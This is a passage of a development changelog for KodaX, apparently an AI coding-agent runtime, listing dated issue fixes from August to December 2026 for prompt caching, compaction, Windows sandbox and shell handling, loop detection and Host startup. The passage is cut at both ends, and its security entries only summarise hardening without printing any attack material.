- Audited all 49 non-resolved backlog rows against `v0.8.0-alpha.1` (`HEAD`) and resolved 18 already-shipped or retired-architecture entries: **082** (136 tests in `packages/llm/src`), **091** (first-class MCP / `web_search` / `web_fetch` / `code_search` / RepoIntel v2), **092** (FEATURE_270 Actor tree + FEATURE_323 Session wake), **093** (Host v2 + `/browser` + ACP + stdio bridge + Space), **094–099** (v0.6.13 umbrella refactor debt superseded by FEATURE_314/322/324 and S4 cleanup), **110** (`/mcp status|refresh`), **118** (`build-bundle.mjs` + `production-env.cjs`), **119** (`role-prompt.ts` + FEATURE_193/ADR-043), **120** (Host-backed `canQueueFollowUps`), **124** (FEATURE_270 / ADR-084), **141** (historical pre-v0.7.49 Linux CI bugs), **184** (`sed`/`awk` excluded from `isBashReadCommand` with regression tests), and **185** (governed learning lock retired by FEATURE_309).
- Narrowed **Issue 437** to `sessions/.write-locks/<id>.lock.queue` only (`memory-review-inbox/` retired in FEATURE_309).
- Verified **Issue 324** superseded by TUI v2 (`FEATURE_324`: `diff-viewer-model.ts` preserves all repeated same-file edit diffs; `collapseToolCalls` has no production callers) and fixed/resolved **Issues 482** (request-only compaction fallback when `supportsEphemeralSuffix() === false`), **392** (real BFS shortest cycle reconstruction inside `cyclic_dependencies` SCCs), **389** (zero-copy lone UTF-16 surrogate repair in `prepareProviderPayload`), **321** (`user` vs `runtime` cancellation source attribution), and **323** (non-429 4xx quota/rate-limit wording excluded from retryable rate-limit classification in both `coding` and `llm`).

### 2026-12-09: v0.7.97 prompt-cache stabilization, Session-view notice order and Host startup

- Prompt cache: the tool list of a managed Run no longer changes within a
  Session. `worktree_create`, `worktree_remove` and `session_history_read`
  always ride `tool_call`, `visual_inspect` and `visual_read_pixels` always
  stay behind `tool_search`, and `exit_plan_mode` stays listed outside Plan
  mode and is refused there. The direct Agent path no longer rewrites
  `tools[]` after `tool_search`. A compaction summary request reuses the
  tools, system prompt, reasoning setting and cache key of the Session's
  last root model request and keeps the cache breakpoint on the cached
  messages; a record that no longer matches the stored transcript is not
  used. Without `compaction.reasoning` the summary request inherits the main
  turn's reasoning setting. Side queries send no message-level cache
  breakpoint. New optional surface: `cacheAffinityKey` on `session.create`,
  `baseProvider` on a custom provider entry and
  `KodaXProviderStreamOptions.messageCacheBreakpoint`. Cherry-picked from
  `KodaX-next-dev` (`6332fac24`, `6787fa6a8`) without the idle cache warmer
  and without next-step suggestions.
- Manual compaction guard: `sessions.compact()` and `/compact` reuse the
  recorded prefix only while the Provider lowers `ephemeralSuffix` onto the
  wire. Three product-client compaction tests failed because their Providers
  never received the custom instructions. Automatic compaction has the same
  gap for runtime-registered Providers (Issue 482, open).
- One stale assertion: a summary request inherits the reasoning setting of
  the main turn when `compaction.reasoning` is not set; the live-settings
  test still expected `false`.
- Six stale cases of the native visual harness
  (`benchmark/visual-harness/native-task-cell.test.ts`): each fixture
  transport told a summary request from a primary one by the absence of
  `todo_update` in `tools`. A summary request that reuses the recorded
  prefix carries the primary tools, so the transports now also check for
  the compaction instruction on the wire.
- Session view: a retry, recovery, rate-limit or auto-compact notice stays
  ahead of the thinking and answer of its attempt on commit, during live
  streaming and after a reload, also when a full `replace` retry wipes the
  partial output of a failed attempt. The anchors stay Host-internal; the
  public `ClientViewItem` is unchanged.
- `kodax daemon serve` loads Host extensions only after it owns the daemon
  slot. A redundant invocation had loaded every extension module before it
  reported that the daemon is already owned.
- The Host rebuilds the persisted per-Session MCP servers of all Sessions in
  parallel at startup instead of one after another.
- These changes carry no issue number: they were found and fixed without a
  recorded issue. Ships in `v0.7.97`.

### 2026-12-07: v0.7.97 shell, loop-breaker, compaction and stream hardening backported from `KodaX-next-dev`

- Windows shell: `powershell` and `pwsh` commands run through a UTF-16LE
  Base64 `-EncodedCommand` with UTF-8 output encoding, so multi-line quotes
  and non-ASCII output survive and PS 5.1 prints no CLIXML progress noise;
  a native command's exit code is kept and stderr alone no longer turns
  exit 0 into a failure. A command whose encoded form exceeds the Windows
  32,767-character command-line limit fails before it starts and says to
  write a script file. Under `cmd.exe` a heredoc, a multi-line inline
  interpreter command or a raw line break fails closed with the same advice;
  cmd used to truncate the command silently and often exit 0 without output.
  The shell line in a prompt's `## Environment` block and in a child agent's
  briefing follows the configured `shellExecution.shell.kind`.
- Loop circuit breaker: the in-process detector warns on the third exact
  repeat and blocks the fifth, warns after three rounds and blocks after
  five rounds of an alternating cycle of two to four calls, and warns after
  four and ends the Run after eight failures of the same tool in a row,
  whatever the arguments. Volatile metadata keys are ignored when two calls
  are compared, a failed call never counts as progress, and a deterministic
  block does not wait for the sidecar verdict. Three interventions in a row
  without progress end the Run with `stall_circuit_breaker` and no further
  model call, for native and `script_exec` calls alike. That reason reaches
  only the Runner result; the managed Run reports `COMPLETE` without it
  (Issue 480, open). Progress is decided by tool name, so a tool that an
  embedder, an extension or a Host lease adds never resets the count
  (Issue 481, open).
- Compaction: the protected tail is at most 25,000 tokens and never more
  than a fifth of the trigger, the post-compaction attachment budget is
  25,000 tokens instead of 50,000, the checkpoint tells the model to keep
  taking tool actions, and a permanent 401, 402, 403 or quota error trips the
  compaction circuit breaker at once instead of after three attempts.
- `context.allowBackgroundShell: false` makes a host reject
  `run_in_background` and offer `bash` only inside `script_exec`; child
  agents inherit it. When `read` is only a Script leaf, a spilled tool result
  points to `tools["read"]` inside `script_exec`.
- A repetitive runaway stream on one channel (text, thinking or tool input)
  is aborted after at least 16,384 characters with `RunawayStreamError`
  instead of being retried as a stalled stream.
- Windows sandbox SID probe: `WTSEnumerateProcessesW` fails with
  `ERROR_BAD_LENGTH` when a process starts or exits during the call, which
  made the probe fail at random on a busy machine. It now asks again up to
  eight times before it reports the error. Found by the native test
  `current_user_has_processes_and_the_probe_tree_is_ignored`; no issue
  number.
- These changes carry no issue number except Issues 480 and 481: they were
  found and fixed on `KodaX-next-dev`. Ships in `v0.7.97`.

### 2026-12-07: v0.7.97 stable: Issues 444-447 and the fixes backported from `KodaX-next-dev`

- Sandboxed commands can no longer read MCP OAuth tokens and client secrets:
  POSIX sandboxes mask `mcp-tokens/` and `mcp-clients/`, and on Windows those
  directories get an owner-only DACL when written and before the first
  sandboxed command. On Windows the provider `auth.json` relies on its own
  owner-only DACL instead of a deny-write root, whose sandbox grant also
  allowed reads.
- Skill loading and the `skill` tool reject symlinks that escape the Skill
  root directory.
- ADR-091 KodaX state-directory matching checks only top-level directories
  under `KODAX_HOME`, so a nested user folder such as
  `wikis/demo/wiki/runtime` stays writable.
- A normalized `edit` / `multi_edit` match keeps the line break after the
  replaced block (Issue 444); a Run with no reasoning setting no longer fails
  on an always-thinking model (Issue 445); the episode reviewer drops
  out-of-set targets with a warning and maps a badly formed Memory key to a
  supported one (Issues 446, 447).
- `ask_user_question` accepts partial multi-question answers; `kodax
  execpolicy check` takes `--permission-mode`; saved Runtime configuration
  reads and writes the `extensions` the Host loads from
  `integrations/extensions.json`; a child turn honors the Run's `maxIter`;
  model-level vision checks pass the active model to custom and
  Anthropic-compatible providers, `read` refuses a local image on a model
  without image input, and history search and reads stay on the active branch
  across compactions; `script_exec` preserves `ToolExecution` identity across
  `beforeToolInvoke`.
- The fixes above and every earlier fix of the line that this ledger still
  marked unreleased ship in the stable `v0.7.97` release.

### 2026-12-06: Issues 476, 477, 478 and 479

- The Windows Host runs its native helpers in place and never copies them at
  startup (ADR-104); helper failures carry non-retryable codes; the helper
  carries VERSIONINFO and an asInvoker manifest that the build checks; a
  junction-moved profile no longer fails provisioning. Ships in
  `v0.7.97-rc.11`.

### 2026-12-06: FEATURE_332 with Issues 473, 474 and 475

- 473: the Auto reviewer knows a host-lent tool. Its projection and declared
  effect reach the reviewer, and a lent write is reviewed as a change outside
  the session. Undeclared extension tools and constructed-runtime tools get
  the same default.
- 474: the stall sidecar keeps the text of a result that also carries an
  image.
- 475: observe → act → observe is not a stall. Any tool that declares an
  external effect counts as progress.

### 2026-12-03: Issues 460, 461 and 462

- 460: `kodax -p` waits for the view that shows its Run ended, and the Host
  keeps a temporary Session until no client observes it, so long replies
  print whole.
- 461: a Run on a lent credential no longer starts a note reflection that
  fails after the lease ends; the session waits for a Run that can pay.
- 462: the legacy memory curator stays off while notes are on. Tests run
  the default note memory.

### 2026-12-03: Issue 459

- Leaving the memory tools out of a Session's tools now turns Host memory
  off: no memory prompt section, no note follow-up or reflection. A2A Runs
  and their child Agents no longer read the owner's note indexes.

### 2026-12-02: Issue 458

- A Worker without `spawn_agent` no longer says delegation is unavailable,
  and the Agent collaboration and repository-tool blocks render only with
  their tools, so an app's own delegation tools are used.

### 2026-11-30: Issue 457

- A2A serving no longer holds Host startup: recovery writes the task file
  once, startup waits at most 3 seconds for A2A, and a serving failure is
  shown with its fix and retried (ADR-093). Ships in `v0.7.97-rc.7`.

### 2026-11-30: Issue 456

- The Windows sandbox launch probe starts in the shell's folder instead of
  the Host's cwd, and setup that ends unready returns `error` and `code`
  (`launch_probe_failed`). Ships in `v0.7.97-rc.7`.

### 2026-11-28: Review follow-ups for Issues 451, 452, 453 and 454

- 452: AMA Runs set the model's pixel cap too; the first fix set it only on
  the direct run path.
- 451: a user's Stop no longer marks the Run `degradedContinue`.
- 453: the oversized-frame replacement moved to
  `src/runtime-daemon/oversize-frame.ts`.
- 454: text that only starts like a data URL stays in the record.
- 452: the AMA context check sets the cap of the model it resolved each
  turn, so a mid-Run model switch prices images right away.
- 451: the unused `degradedContinue` plumbing is gone; the public field is
  deprecated.
- 454: line-folded base64 data URLs are replaced again.

### 2026-11-28: Issue 454

- Script call records keep a size and hash in place of an inline base64
  data URL. The tool still receives the whole image. Ships in `v0.7.97`.

### 2026-11-28: Issues 452, 453 and 454

- Image token estimates follow the sent size and the model's pixel cap
  (6.1 MP for GLM, 1.15 MP otherwise), and the auto-compaction notice shows
  the size after compaction. Ships in `v0.7.97`.
- A Run result no longer copies every extension record of the Session,
  an oversized daemon response fails only its request with
  `response_too_large`, and oversized notifications degrade per
  subscription. Ships in `v0.7.97`.
- Recorded Issue 454: inline base64 images in Script tool calls are
  stored in the session file several times.

### 2026-11-28: Issue 451

- The AMA work budget counts model turns of the Run and its sub-agents:
  500 by default, asked at 450, +500 per approval. The dialog uses one unit
  and no English summary, Stop ends the Run, and a headless Run extends
  silently. Ships in `v0.7.97`.

### 2026-11-28: Issues 449 and 450

- Requests scale images over 8000 px on a side. When a provider rejects a
  request, images the model never accepted are retried at 2000 px and then
  omitted, whatever the error text says. The recovery placeholder carries
  the provider's reason, the Anthropic client stops refusing large
  non-streaming requests, and a 4xx is no longer reported as a timeout.
  Ships in `v0.7.97`.
- When the same content rejection ends two Runs of a session in a row, the
  failure is marked `historyRejected`. The REPL suggests `/recover`, and
  Host clients can offer `sessions.recoverSession`. Ships in `v0.7.97`.

### 2026-11-27: Issue 448

- Windows sandbox setup asks for UAC once and waits up to 10 minutes for it,
  separately from the setup steps. Failures carry stable codes, a second
  caller waits for the running setup, and an interrupted setup has its own
  diagnostic. Ships in `v0.7.97`.

### 2026-11-26: Issues 446 and 447

- The episode reviewer's out-of-set targets are dropped with a warning, so
  automatic Memory writes are no longer rejected for citing evidence
  (Issue 446).
- A badly formed Memory key is mapped to a supported one instead of
  discarding the whole review (Issue 447).

### 2026-11-26: Issues 444 and 445

- A normalized `edit` / `multi_edit` match keeps the line break after the
  replaced block (Issue 444).
- A Run with no reasoning setting no longer fails on an always-thinking
  model (Issue 445).

### 2026-11-23: Issue 442

- Gemini and pi-messages replay another model's tool calls as structured
  calls instead of text. Gemini drops unsigned empty parts, and the
  Anthropic-compatible serializer drops empty text blocks, which fixes two
  400s found by the live matrix. pi is not tested live. Ships in `v0.7.97`.

### 2026-11-22: Issues 434, 435, 436 and 437

- Windows process snapshots, start identities and exact termination run
  through the native helper instead of PowerShell, and the managed-child
  owner identity is read once. With concurrent bash load a submitted message
  shows in 1.5–2.1 s instead of 5.3–7.3 s. Ships in `v0.7.97`.
- The memory review scan takes a session's locks only when that session has
  a stale claim. One scan of a large inbox dropped from about 18 s to about
  2 s. Ships in `v0.7.97`.
- Issue 436 is traced to tests that ran before the per-worker test home
  (`fee13b700`); leaked local data is cleaned with the owner's confirmation.
- Issue 437 records that per-session directories are never reclaimed.

### 2026-11-22: Issue 433

- An extension handler's internal tool calls no longer appear as Session view
  tool items. Their progress shows on the model-issued call, including calls
  made through `tool_call`. A finished Run leaves no running or
  awaiting-approval items, and old sessions drop the orphan records.
  Ships in `v0.7.97`.

### 2026-11-22: Issues 431 and 432

- Preferred strict tools fall back to non-strict when a schema node has no
  type, and a session stops resending constraints its provider already
  rejected. Rate-limit detection no longer matches bare words like "limit".
  Gateway, Cloudflare 520/524/525 and mid-reply cut errors are retried, and
  `finish_reason: "error"` is treated as an incomplete stream. Ships in `v0.7.97`.

### 2026-11-21: Issue 430

- The daemon preflight reuses unchanged Session metadata and the Session list,
  so a check with no Run takes about 40ms instead of seconds on a large Host.
  A Session busy with another write is retried instead of failing the
  preflight. Ships in `v0.7.97`.

### 2026-11-21: Issues 424 and 425

- A client exit whose cleanup failed no longer blocks every later start once
  the Host exit is verified. A cleanup exception is recorded as `unknown`, and
  the requested Host stop still runs. A Session's malformed-record warning is
  logged once per process instead of on every read. Ships in `v0.7.97`.

### 2026-11-20: Issue 423

- A2A Runs no longer read or write the Host owner's memory. Ships in `v0.7.97`.

### 2026-11-20: Issue 422

- Text tools can no longer rewrite a trusted project's Exec Policy when the
  workspace is reached through a directory alias, and a trusted root now
  matches its project through an alias. Ships in `v0.7.97`.

### 2026-11-20: Issue 421

- On Node 20 and 22 a Stop reaches the provider HTTP stream again: undici
  dropped the abort after a GC when a fetch used `redirect: 'error'`, so the
  Run waited for the body timeout and reported a network failure. Managed
  Runs also stop promptly when a provider ignores its signal. Ships in `v0.7.97`.

### 2026-11-19: Issue 419

- Constructed tools and agents load at startup only with a machine-local
  approval record; a repository can no longer ship an "active" tool that runs
  on open. Earlier activations need one re-activation; ships in `v0.7.97`.

### 2026-11-18: Issue 418

- A2A Tasks in one principal's context continue one Runtime Session, so a
  follow-up Task sees the earlier exchanges (Issue 418, ADR-077).

### 2026-11-17: Issues 416-417

- Provider requests send `X-Session-Id`, new session ids are UUIDv7 and REPL
  `/clear` starts a new session (Issue 416, ADR-077). Host `create`/`fork`
  reject session ids that are not plain portable names (Issue 417).

### 2026-11-17: Issues 412, 413 and 414

- A Stop whose sibling interruption save commits after its deadline now
  settles instead of failing every retry; Runtime terminal-save failures no
  longer crash the daemon; ships in `v0.7.97`.
- Issue 413 resolved: an unconfirmed Actor tree now ends the Run `failed`
  with `effectOutcome: unknown` and fences the Session until repair or
  restart; `actorSettlementConvergence` is `3`; ships in `v0.7.97`.
- Remaining limits recorded as Issue 414.

### 2026-11-13: Issue 410

- A principal-scoped client exit stop refuses `connected_clients` before
  draining or running the preflight; shipped in `v0.7.97-beta.9`.

### 2026-11-12: Issue 409

- Replaced the PowerShell Add-Type daemon Job probe and startup Job supervisor
  with the bundled native runner, retained failed-start cleanup handles, made
  `child_exit` retryable and required a live competing startup owner; shipped in
  `v0.7.97-beta.8`.

### 2026-11-12: Issue 408

- Resolved the Space SDK image text/attachment/capability report and added
  structured extension approval attribution; shipped in `v0.7.97-beta.7`.

### 2026-11-11: Issue 407

- Resolved Issue 407 through FEATURE_305 T3 (legacy-slot Host discovery) and
  T4 (one-time merge of legacy profile state into the canonical profile).

### 2026-11-10: Issues 406-407

- Recorded and resolved the redirected-CLI failures against Space's `coder`
  Host as Issue 406 (`daemon start` verification and the credential profile
  fence).
- Recorded passive connections, exit receipts and per-profile runtime state
  ignoring the storage owner as Issue 407, folded into the one-Host-per-
  `KODAX_HOME` design.

### 2026-11-10: Issue 405

- Recorded and resolved the Space/CLI Host sharing report: a launcher now uses
  any Host that satisfies its capabilities, and version or build differences
  only trigger replacement when that is possible.

### 2026-11-10: Issues 402-404

- Recorded and resolved the Anolis 7 report (glibc 2.17, kernel 4.18): a failed
  native text addon load is final for the process, Linux addons build against
  glibc 2.17, and kernels before 5.8 prove mount identity through procfs fdinfo.

### 2026-11-10: Issues 400-401

- Recorded and resolved agent-home growth: retired runtime state expires in Host
  idle maintenance, `daemon.log` rotates at 2 MiB, and an explicit Session
  delete removes that Session's own runtime state.
- Recorded the memory review inbox retention gap as Issue 401 (Open).

### 2026-11-10: Issue 399

- Recorded and resolved Windows sandbox host fallback after an external program
  replaced a top-level profile file. File roots are now re-applied at
  admission. A directory with missing ACEs degrades to unreadable for one
  command. The REPL shows one footer notice that changes only with the state.

### 2026-11-10: Issue 398

- Recorded and resolved the slow cold Host start caused by rereading
  unresolvable Run child records; extinct ones are now isolated in
  `.unresolved/`.

### 2026-11-09: Issue 395 historical failure comparison record

- Recorded the oversized-output Runtime test's original signature, concurrent
  workload, missing evidence and recurrence capture procedure as `needs-info`.
- Kept independently fixed Shell defects and successful repetitions separate
  from the still-unclassified historical occurrence.

### 2026-11-04: Issues 378-385

- Resolved extension tool policy gaps (378, 379), model installation of
  Host-loaded extensions and integrations (380), and `web_fetch` access to cloud
  metadata and public-to-private redirects (381).
- Resolved User Skill discovery ignoring `KODAX_HOME` (382).
- Recorded the unconfirmed Volcengine instance metadata address (383, Open).
- Resolved nested workflows and CLI print-mode commands ignoring `KODAX_HOME` (384).
- Extended model write protection to the agent home of an open inline Runtime (385,
  2026-11-05).

### 2026-10-29: Issues 374 and 375

- Preserved non-interactive outcomes and rejected client-authored question timeouts.
- Closed constrained Skill shell-pattern command chaining, including cmd and
  PowerShell quoting differences; unrestricted rules still obey Host authorization.
- Added deterministic regressions and linked acceptance contracts above.

### 2026-10-21: Issue 322 summarizer breaker repaired

- Preserved prior failures across irreducible-input capacity errors and
  partial summaries in SA/AMA, with red/green regressions and 137 passing
  focused tests. Fixed locally after v0.7.97-alpha.9; unreleased.
- Recorded the broader context self-recovery proposal separately from the
  completed breaker fix. The 2026-10-22 continuation adds independent child and
  Host-restart recovery, fresh authorization binding and bounded real-model
  constraint acceptance; evidence and remaining contract boundaries are in the linked guide.

### 2026-09-27: Command feedback and history boundary repairs

- Resolved Issues 352–347: durable command feedback, reverse wheel routing, bounded/cancellable browse waiting, and complete canonical item fallback. Details and isolated verification are in the Issue 352 regression guide.

### 2026-09-26: Ordinary history browsing repaired

- Resolved Issue 350 with Host-owned, bounded history paging, stable reading
  anchors and live execution controls. Source/bundle live PTY retention
  scenarios and bidirectional paging checks pass; physical mouse delivery
  remains a separate manual check.

### 2026-09-20: REPL fixture lifecycle and Windows startup handoff fixed

- Resolved fixture teardown Issue 336 and production startup handoff Issue 337
  with independent review, controlled performance measurements and execution
  regression checks. Full-run failures and baseline controls remain documented.
### 2026-10-01: Unreleased SDK and documentation audit

- Review the eight commits after `v0.7.96-rc.13` and the pending sandbox/CI
  changes. Managed and coding Runtime paths share journal recovery; embedded
  and daemon execution share the implementation, and public types/exports
  are present. Align the public SDK guide, sandbox/provider configuration
  guides, and Unreleased changelog with the final behavior and its limits.
- Ten focused source files pass 135 tests, the SDK journal handoff cases pass
  3 selected tests, and bundled SDK credential/daemon compaction checks pass
  15 tests. Source/test type checks, all 13 SDK declaration bundles, and the
  CLI/SDK bundle build pass. These checks are not a full release matrix or
  desktop-package acceptance. No live provider call is made by this audit.
- Record Issue 344's remaining eval budget/evidence gap. Issue 342's original
  unexpected REPL exit also remains unresolved.

### 2026-10-01: Issues 342 and 343 investigated

- Record the unexpected REPL exit as unresolved, with original Run evidence,
  a full-TTY trace replay, and a temporary process lifecycle observer.
- Isolate Windows sandbox unit fixtures from the live native cache; verify
  host tests concurrently with a real 120-second sandbox Session. Running the
  native provisioning suite inside a restricted sandbox remains unsupported.

### 2026-09-07: Issue 332 resolved (bundled Provider credential scope identity)

- Unified esbuild workspace resolution and added production-graph checks plus
  real daemon credential/compaction tests to the CI and release gates.

### 2026-09-03: Issue 328 resolved (Linux glibc 2.28 native ABI)

- Linux x64/arm64 FEATURE_295 native text authorities now build in
  digest-pinned `manylinux_2_28` images with Rust 1.98.0. CI and release jobs
  reject staged addons that require any `GLIBC_*` version newer than 2.28;
  trusted transaction semantics remain unchanged.

### 2026-09-01: Issue 327 resolved (bare resume Bun/Windows input handoff)

- Confirmed against the checksum-matched v0.7.96-alpha.5 Windows ZIP and a
  Session-free two-renderer harness. Successful selection now transfers
  raw-mode ownership from the picker to the owned REPL without weakening
  cancellation, failure, classic REPL, or final terminal cleanup. The rebuilt
  Bun 1.4.0 Windows executable accepts input after resume in a real PTY.

### 2026-08-28: Issue 325 resolved (Windows boot-identity helper restore)

- Restored `windowsAclPowerShellExecutable()` so the Windows boot-identity
  probe resolves PowerShell 7 or Windows PowerShell 5.1 again; exit settlement
  stops crashing with `ReferenceError` and cleanup verification works on
  Windows. v0.7.96-alpha.1 is broken on Windows; upgrade to alpha.2.

### 2026-08-28: Issues 321-324 recorded (post-FEATURE_295 review follow-ups)

- Review of the 13 commits after FEATURE_295 recorded four Medium follow-ups:
  user attribution on every cancellation terminal (321), irreducible-input
  compaction resetting the summarizer breaker counter (322), quota-worded
  non-429 errors reporting as upstream errors while retrying as rate limits
  (323), and identical-stat same-file edits still collapsing to the last diff
  (324). All four are follow-up fixes; none block the 0.7.96 release.

### 2026-08-28: Issue 320 resolved (Unix pre-lock target read race)

- Unix trusted text commits derive the namespace slot without opening the
  target, then perform content and identity validation only after acquiring the
  cross-process slot lock. A peer atomic replace now yields stale instead of a
  false hard-link error; real hard links remain denied.

### 2026-08-28: Issue 319 resolved (Electron ASAR physical native artifacts)

- Packaged Electron embeds explicitly unpack KodaX native artifacts and the
  Windows ASRT runner instead of depending on virtual ASAR file metadata.
- Embedded-manifest loading maps only to an existing `app.asar.unpacked`
  sibling and retains all stable-file, bounded-read, digest, and protected-cache
  verification.

### 2026-08-27: Issue 318 resolved (allow-root ancestor ACL propagation)

- Native shell admission no longer writes traversal ACEs to private ancestors;
  persistent capability changes are exact-root only.
- Enabled Windows traverse privilege preserves reachability without widening
  ancestor content authority, and a cold `%TEMP%` shell now starts within the
  existing launch budget.

### 2026-08-27: Issue 317 resolved (hash-pinned package hardlink import)

- A package-store hardlink is accepted as an ASRT source only in bundled builds
  after a handle-bound bounded read matches the embedded release digest;
  development manifests and sources remain single-link.
- The protected executable cache remains single-link, ACL-protected, and
  hash-verified, so installation layout no longer triggers ordinary-permission
  fallback without weakening the execution boundary.

### 2026-08-27: Issue 316 resolved (concurrent Windows reader/replace race)

- Trusted text commit now holds a target delete/write reservation across final
  CAS and atomic replacement and uses compatible-reader POSIX rename semantics.
- Continuous readers observe only complete old/new revisions; an external write
  before final CAS still returns stale without overwriting the newer content.

### 2026-08-27: Issues 313-315 resolved (legacy ACL, fixed-root serialization, and native staging)

- Legacy shared-account ACEs no longer fail shell admission, removing the
  reboot/setup lockout without recursive cleanup. The account SID remains for
  required subprocess compatibility, and Issue 309 records the resulting
  explicit child-DACL authority residual.
- Fixed sensitive-root denies are native, persistent, and setup-time. Cold
  admission idempotently guards an exact sensitive directory created after
  setup, while independent command lifetimes remain parallel.
- Native artifact staging uses a short random same-directory name so a valid
  final cache path is not rejected by PowerShell 5.1's legacy path limit.

### 2026-08-27: Issue 312 resolved (dead native control request self-healing)

- Explicit Windows sandbox setup now retires only expired dead-owner request
  records and proven-drained terminal records before repairing a host-owned
  control DACL.
- Live, unexpired, malformed, unknown, and ACL-recovery records remain
  fail-closed; doctor continues to perform no repair.
- The complete real Windows policy suite now runs after a simulated drift and
  recovery without poisoning every later shell test.

### 2026-08-27: Issues 310/311 resolved (Windows text-owner and Runtime cursor self-healing)

- Trusted Windows text replacement now self-heals old/current sandbox-owned
  files into trusted-host ownership and preserves the ordered effective ACE
  policy without freezing stale inherited authority; Windows may canonicalize
  DACL protection/inheritance control at namespace commit. A legacy
  low-integrity label is normalized instead of being reapplied by a host that
  cannot safely assign it.
- Session sequence persistence no longer depends on Windows DELETE sharing;
  lock-held durable cursor writes retry transient sharing conflicts and recover
  a truncated cursor from durable event ledgers.
- Workspace-local `.kodax/runtime` is now denied to sandbox shell reads and
  writes even while the surrounding workspace remains writable.

### 2026-08-27: Issue 309 recorded (ambient trustee child-DACL boundary)

- Reproduced the Windows `WRITE_RESTRICTED` compatibility trade-off with a real
  target-created file: after an owner grants Everyone modify, a later token can
  satisfy both access-check passes without the earlier root capability.
- Rejected an inheritable OWNER RIGHTS deny after real tests proved it also
  blocks the trusted host from managing existing host-owned deny roots.
- Confirmed with real Node/cmd/PowerShell probes that the primary sandbox-user
  SID must remain alongside logon/Everyone for subprocess compatibility. Read
  access uses the shared sandbox group and exact write clauses use capabilities;
  Issue 309 stays open for all retained ambient
  trustees; trusted text tools remain outside this boundary.

### 2026-08-27: Issue 308 recorded (ASRT Windows distinct-policy proxy capacity)
- FEATURE_295 now pools one ASRT Windows network broker per exact network
  policy and setup generation inside a Runtime process, so concurrent
  same-policy shell commands no longer multiply fixed proxy-port consumption.
- ASRT 0.0.65 still provides no authenticated per-connection identity for
  routing different policies through one ingress. Distinct policies and
  Runtime processes therefore remain bounded by five simultaneous brokers in
  the ten-port range. The issue stays Open rather than weakening policy,
  widening WFP exposure, or restoring a command-lifetime serialization lock.

### 2026-08-26: Issue 307 recorded (Windows v2 upstream bootstrap boundary)
- KodaX creates every final shell target in its no-breakaway Job through the
  creation-time Job attribute, and it hardens/authenticates the ASRT-created
  runner before accepting target work. ASRT itself still starts that runner
  under the shared sandbox account before KodaX code executes, so KodaX cannot
  atomically apply a runner process DACL or Job at creation. A concurrently
  compromised process under that account therefore retains a narrow pre-main
  race against the runner. Closing it requires ASRT to accept creation-time
  process/thread security descriptors or a privileged spawn service; adding a
  post-spawn KodaX patch would only disguise the same race. Current Codex
  `2764e836` has the same `CreateProcessWithLogonW` runner-bootstrap residual,
  while assigning the final target Job at process creation. KodaX sets inherited
  error mode in its host before ASRT launch and again in runner `main`, which
  covers final-target faults. An image loader failure before runner `main`
  still depends on ASRT preserving that inherited mode and is therefore inside
  this same upstream bootstrap window. FEATURE_295 does
  not broaden this residual to trusted text tools, which never use ASRT.

### 2026-08-25: Issue 304 resolved (v0.7.96-alpha.1)
- Workspace session closes now defer behind live leases (defer-before-evict,
  lease re-check at fence commit, entry-registered in-flight drain set) so a
  long-lived background command keeps its session reusable instead of parking
  a reset that fails every later text mutation closed.
- Cleanups that never started no longer poison the Windows sandbox owner
  account; cleanup RPC timeouts retire only the timed-out request; and
  standalone SDK admission fails structurally behind leased sessions instead
  of pre-clearing the cache and terminating them.
- Pending session resets are scoped per policy key (keyless resets and all
  ACL transitions stay globally blocking), and text mutations carry
  structured unavailability reasons through to the user-facing error.

### 2026-08-24: Issue 304 opened
- Documented the Windows pending-reset fail-closed collision with long-lived
  background sandbox commands: a parked workspace session close keeps
  `pendingWorkspaceSessionResets` non-empty, and `getWorkspaceSession` returns
  `undefined` immediately, so every later sandboxed text mutation reports
  unavailable. Pinned current semantics with a regression test; deep fix needs
  a design decision (bounded wait, lease-aware close abandonment, or fence-owner
  sharing).

### 2026-08-24: Issue 303 resolved (v0.7.96-alpha.1)
- Bundled Windows builds now ship a `vendor/srt-win/<arch>/srt-win.exe` sidecar
  and resolve it from `resolveSrtWinSourcePath()` instead of the ASRT
  library's module-relative lookup, which points onto Bun's virtual `B:\`
  drive inside `--compile` binaries.
- Windows sandbox setup prepares the runner first and passes its resolved
  spawn descriptor to `installWindowsSandbox()`, so account provisioning no
  longer re-runs the broken library lookup on machines without an existing
  sandbox account.

### 2026-08-23: Issue 302 resolved (v0.7.95)
- Delayed the coding `onComplete` signal until extension completion and
  asynchronous result finalization have produced the authoritative result.
- Preserved the Runtime's lost-executor-Promise fallback and added a CAP-005
  ordering regression so A2A cannot publish an empty successful answer again.
- Made completion observers post-finalization notifications whose failures are
  diagnosed without rewriting persisted terminal facts.

### 2026-08-21: Issue 300 resolved (v0.7.94)
- Replaced ASRT wildcard git trust with a bounded authorized-root set, including
  repo-bearing read grants that remain prioritized under the eight-root cap.
- Added verified linked-worktree and submodule metadata relationships, a
  minifier-safe shared broker implementation, and fail-closed malformed-env
  handling.

### 2026-08-20: Issue 300 opened
- Documented the misaligned sandboxed git trust set: read-authorized roots are
  never emitted as `safe.directory`, linked-worktree sessions fail on missing
  `<main>/.git` read access (not on ownership), and more than eight write roots
  collapse ASRT's emission to `safe.directory=*`.
- Fix in progress: per-exec argv-level takeover of the `GIT_CONFIG_*` set with
  the exact authorized-root list (never `*`), linked-worktree gitdir read grants
  plus gitfile write guards, and a `gitSafeDirectory` v4 marker field for stale
  daemon detection. Detection: a daemon capability snapshot whose
  `sandboxRuntime` object lacks `gitSafeDirectory` predates the fix.

### 2026-08-19: Issues 297, 298, and 299 resolved (v0.7.93)
- Ended the 170-second orderly Windows exit wait when the exact owner already
  persisted a terminal `failed` shutdown outcome.
- Added a machine-lock-scoped recovery-only path for previous-boot ACL marker
  sets and kept same-boot or unverifiable markers fail-closed.
- Classified isolated Anthropic/OpenAI `APIUserAbortError` objects as
  `AbortError` so managed Stop stays interrupted before credential redaction.

### 2026-08-18: Issue 296 resolved (v0.7.92 development)
- Rebuilt resumed terminal history from the bounded canonical message projection
  before applying lossy `uiHistory` display metadata and UI-only entries.
- Bounded canonical and restored UI-only history independently so sparse command
  tails cannot evict the canonical conversation window.
- Kept presentation-only `agent-completed` / `task-completed` events host-owned
  when a non-empty CLI `uiHistory` exists.

### 2026-08-16: Issue 293 resolved (Unreleased)
- Made managed run/runtime context envelopes topology-transparent to ordinary
  conversation history while preserving raw audit history and legitimate
  repeated content.
- Invalidated v3 conversation page caches so affected Sessions rebuild the
  corrected projection on first open or pagination.

### 2026-08-12: Issue 291 resolved (v0.7.86)
- Atomically recovered only provably dead inline owner fences during daemon
